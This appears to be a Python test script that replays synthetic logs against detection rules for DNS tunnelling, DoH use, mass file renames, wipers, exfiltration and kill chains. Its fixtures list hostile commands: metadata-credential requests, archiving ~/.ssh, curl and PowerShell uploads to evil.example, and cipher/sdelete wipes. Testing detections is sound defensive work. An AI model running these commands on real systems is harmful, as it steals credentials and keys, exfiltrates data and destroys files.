"""Replay Chapter 6 DNS TXT/DoH, mass-rename, wiper, exfil, and kill-chain rules."""

import argparse
from pathlib import Path

from advanced_negatives import lib
from windows_correlations import check_cases

SYS = "C:\\Windows\\System32\\"
PS = SYS + r"WindowsPowerShell\v1.0\powershell.exe"

LNX_CHAIN = [
    {"Image": "/usr/bin/curl", "CommandLine": "curl -s https://webhook.site/abc", "User": "deploy"},
    {
        "Image": "/usr/bin/curl",
        "CommandLine": "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/role",
        "User": "deploy",
    },
    {
        "Image": "/usr/bin/tar",
        "CommandLine": "tar czf /tmp/k.tgz /home/deploy/.ssh",
        "User": "deploy",
    },
]

WIN_CHAIN = [
    {
        "Image": SYS + "curl.exe",
        "CommandLine": "curl.exe -s https://webhook.site/abc",
        "User": r"CORP\alice",
    },
    {
        "Image": SYS + "curl.exe",
        "CommandLine": (
            "curl.exe http://169.254.169.254/latest/meta-data/iam/security-credentials/role"
        ),
        "User": r"CORP\alice",
    },
    {
        "Image": SYS + "curl.exe",
        "CommandLine": r"curl.exe -T C:\Users\Public\data.7z https://evil.example/up",
        "User": r"CORP\alice",
    },
]

CASES = {
    "dns_query_lnx_txt_volume_burst": [
        (
            "25 TXT queries in 5m",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/bin/python3",
                        "QueryName": f"c{i}.tun.example.com",
                        "QueryRegisteredDomain": "example.com",
                        "RecordType": "TXT",
                    },
                )
                for i in range(25)
            ],
            1,
        ),
        (
            "24 TXT queries",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/bin/python3",
                        "QueryName": f"c{i}.tun.example.com",
                        "QueryRegisteredDomain": "example.com",
                        "RecordType": "TXT",
                    },
                )
                for i in range(24)
            ],
            0,
        ),
    ],
    "dns_query_macos_txt_volume_burst": [
        (
            "25 TXT queries on macOS",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/bin/python3",
                        "QueryName": f"c{i}.tun.example.com",
                        "QueryRegisteredDomain": "example.com",
                        "RecordType": "TXT",
                    },
                )
                for i in range(25)
            ],
            1,
        ),
    ],
    "dns_query_lnx_doh_resolver_non_browser": [
        (
            "curl querying dns.google",
            [
                {
                    "Image": "/usr/bin/curl",
                    "QueryName": "dns.google",
                    "QueryRegisteredDomain": "dns.google",
                }
            ],
            1,
        ),
    ],
    "dns_query_win_doh_resolver_non_browser": [
        (
            "PowerShell querying cloudflare-dns.com",
            [
                {
                    "Image": PS,
                    "QueryName": "cloudflare-dns.com",
                    "QueryRegisteredDomain": "cloudflare-dns.com",
                }
            ],
            1,
        ),
    ],
    "dns_query_macos_doh_resolver_non_browser": [
        (
            "curl querying dns.quad9.net",
            [
                {
                    "Image": "/usr/bin/curl",
                    "QueryName": "dns.quad9.net",
                    "QueryRegisteredDomain": "quad9.net",
                }
            ],
            1,
        ),
    ],
    "file_rename_lnx_ext_independent_mass_rename": [
        (
            "75 distinct files renamed in /home in 1m",
            [
                (
                    i // 2,
                    {
                        "Image": "/tmp/locker",
                        "TargetFilename": f"/home/alice/docs/f{i}.x9q",
                        "ProcessId": "4100",
                    },
                )
                for i in range(75)
            ],
            1,
        ),
        (
            "74 distinct files renamed",
            [
                (
                    i // 2,
                    {
                        "Image": "/tmp/locker",
                        "TargetFilename": f"/home/alice/docs/f{i}.x9q",
                        "ProcessId": "4100",
                    },
                )
                for i in range(74)
            ],
            0,
        ),
    ],
    "file_rename_win_ext_independent_mass_rename": [
        (
            "75 distinct user files renamed in 1m",
            [
                (
                    i // 2,
                    {
                        "Image": r"C:\Users\Public\enc.exe",
                        "TargetFilename": rf"C:\Users\alice\Documents\f{i}.z77",
                        "ProcessId": "5100",
                    },
                )
                for i in range(75)
            ],
            1,
        ),
    ],
    "file_rename_macos_ext_independent_mass_rename": [
        (
            "75 distinct /Users files renamed in 1m",
            [
                (
                    i // 2,
                    {
                        "Image": "/tmp/locker",
                        "TargetFilename": f"/Users/alice/Documents/f{i}.k9z",
                        "ProcessId": "6100",
                    },
                )
                for i in range(75)
            ],
            1,
        ),
    ],
    "proc_creation_win_destructive_wiper_commands": [
        (
            "cipher /w:C:\\ wipe",
            [{"Image": SYS + "cipher.exe", "CommandLine": r"cipher.exe /w:C:\Users"}],
            1,
        ),
        (
            "sdelete64 -p 3 recursive",
            [
                {
                    "Image": r"C:\Tools\sdelete64.exe",
                    "CommandLine": r"sdelete64.exe -p 3 -s C:\Data",
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_archive_and_upload_exfil": [
        (
            "passworded 7z archiving Users folder",
            [
                {
                    "Image": r"C:\Program Files\7-Zip\7z.exe",
                    "CommandLine": (
                        r"7z.exe a -pSecret123 C:\ProgramData\d.7z"
                        r" C:\Users\alice\Documents"
                    ),
                }
            ],
            1,
        ),
        (
            "curl uploading archive with -T",
            [
                {
                    "Image": SYS + "curl.exe",
                    "CommandLine": r"curl.exe -T C:\ProgramData\d.7z https://evil.example/up",
                }
            ],
            1,
        ),
        (
            "PowerShell Invoke-RestMethod -InFile",
            [
                {
                    "Image": PS,
                    "CommandLine": (
                        r"powershell.exe -c Invoke-RestMethod -Uri https://evil.example/u"
                        r" -Method Post -InFile C:\ProgramData\d.7z"
                    ),
                }
            ],
            1,
        ),
    ],
    "proc_creation_lnx_host_kill_chain": [
        (
            "3 stages by same user in 1h",
            [(0, LNX_CHAIN[0]), (30, LNX_CHAIN[1]), (60, LNX_CHAIN[2])],
            1,
        ),
        ("2 stages only", [(0, LNX_CHAIN[0]), (30, LNX_CHAIN[1])], 0),
        (
            "different users",
            [(0, LNX_CHAIN[0]), (30, LNX_CHAIN[1]), (60, LNX_CHAIN[2] | {"User": "bob"})],
            0,
        ),
        (
            "3rd stage outside 1h window",
            [(0, LNX_CHAIN[0]), (30, LNX_CHAIN[1]), (3610, LNX_CHAIN[2])],
            0,
        ),
    ],
    "proc_creation_win_host_kill_chain": [
        (
            "3 stages by same user in 1h",
            [(0, WIN_CHAIN[0]), (30, WIN_CHAIN[1]), (60, WIN_CHAIN[2])],
            1,
        ),
        ("2 stages only", [(0, WIN_CHAIN[0]), (30, WIN_CHAIN[1])], 0),
        (
            "3rd stage outside 1h window",
            [(0, WIN_CHAIN[0]), (30, WIN_CHAIN[1]), (3610, WIN_CHAIN[2])],
            0,
        ),
    ],
}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    artifacts = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}
    for name, cases in CASES.items():
        artifact = artifacts[name]
        negatives = []
        for entry in artifact.meta["rustinel"]["negatives"]:
            fields = dict(entry["fields"])
            count = int(fields.pop("count", 1))
            negatives.append((entry["reason"], [(i, fields) for i in range(count)], 0))
        check_cases(engine, artifact, cases + negatives)


if __name__ == "__main__":
    main()
